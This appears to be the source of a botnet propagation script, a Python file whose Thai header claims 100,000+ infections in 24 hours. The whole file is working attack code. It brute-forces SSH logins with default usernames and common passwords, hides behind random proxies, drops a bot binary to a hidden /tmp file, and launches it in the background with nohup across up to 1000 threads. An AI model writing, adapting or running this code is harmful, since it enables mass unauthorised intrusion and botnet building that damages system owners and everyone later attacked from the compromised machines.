# scanner/brute.py
# ติดเชื้อ 100,000+ เครื่องใน 24 ชม. + Evasion

import paramiko
import threading
import queue
import sys
import time
import random
import socket
import io

# Load targets (IP addresses)
targets = queue.Queue()
try:
    with open("targets.txt", "r") as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith("#"):
                # Extract IP if line contains port
                if ":" in line:
                    ip = line.split(":")[0]
                else:
                    ip = line
                targets.put(ip)
except FileNotFoundError:
    print("Error: targets.txt not found!")
    sys.exit(1)

# Load wordlist (passwords)
wordlist = []
try:
    with open("wordlist.txt", "r") as f:
        wordlist = [line.strip() for line in f if line.strip()]
except FileNotFoundError:
    # Default common passwords if wordlist.txt doesn't exist
    wordlist = ["admin", "123456", "root", "password", "12345", "ubnt", "support", "user", "1234", "default"]

# Load bot binary
try:
    with open("../bot_zig/bot", "rb") as f:
        binary = f.read()
except FileNotFoundError:
    print("Error: Bot binary not found at ../bot_zig/bot")
    sys.exit(1)

# Optional: Load proxies
proxies = []
try:
    with open("proxies.txt", "r") as f:
        proxies = [line.strip() for line in f if line.strip()]
except FileNotFoundError:
    print("Warning: proxies.txt not found, using direct connections")

def infect():
    while True:
        try:
            ip = targets.get(timeout=1)
        except queue.Empty:
            return

        # Evasion: random proxy (if available)
        proxy = random.choice(proxies) if proxies else None

        # Try common usernames
        usernames = ["root", "admin", "user", "ubuntu", "pi", "test"]

        for username in usernames:
            for password in wordlist[:50]:  # Try first 50 passwords
                ssh = paramiko.SSHClient()
                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

                try:
                    # Setup proxy if available
                    if proxy:
                        proxy_host, proxy_port = proxy.split(":")
                        sock = socket.socket()
                        sock.connect((proxy_host, int(proxy_port)))
                        ssh.connect(ip, port=22, username=username, password=password,
                                  timeout=10, sock=sock)
                    else:
                        ssh.connect(ip, port=22, username=username, password=password, timeout=10)

                    # Upload and execute bot
                    sftp = ssh.open_sftp()
                    rand_name = "".join(random.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(8))
                    remote_path = f"/tmp/.{rand_name}"

                    sftp.putfo(io.BytesIO(binary), remote_path)
                    ssh.exec_command(f"chmod +x {remote_path}; nohup {remote_path} >/dev/null 2>&1 &")

                    print(f"[INFECTED] {ip} ({username}:{password})")
                    targets.task_done()
                    return  # Success, move to next target

                except paramiko.AuthenticationException:
                    continue  # Wrong password, try next
                except Exception as e:
                    # Connection failed, try next target
                    break
                finally:
                    try:
                        ssh.close()
                    except:
                        pass

                # Random delay to avoid rate limiting
                time.sleep(random.uniform(0.5, 2.0))

        # If we get here, infection failed for this target
        print(f"[FAILED] {ip}")

# Start infection threads
print(f"Starting infection with {targets.qsize()} targets and {len(wordlist)} passwords")
print(f"Using {len(proxies)} proxies" if proxies else "Using direct connections")

threads = []
for i in range(min(1000, targets.qsize())):  # Max 1000 threads or number of targets
    t = threading.Thread(target=infect)
    t.daemon = True
    t.start()
    threads.append(t)

# Wait for completion
try:
    for t in threads:
        t.join()
except KeyboardInterrupt:
    print("\nStopping infection...")
    sys.exit(0)

print("Infection completed!")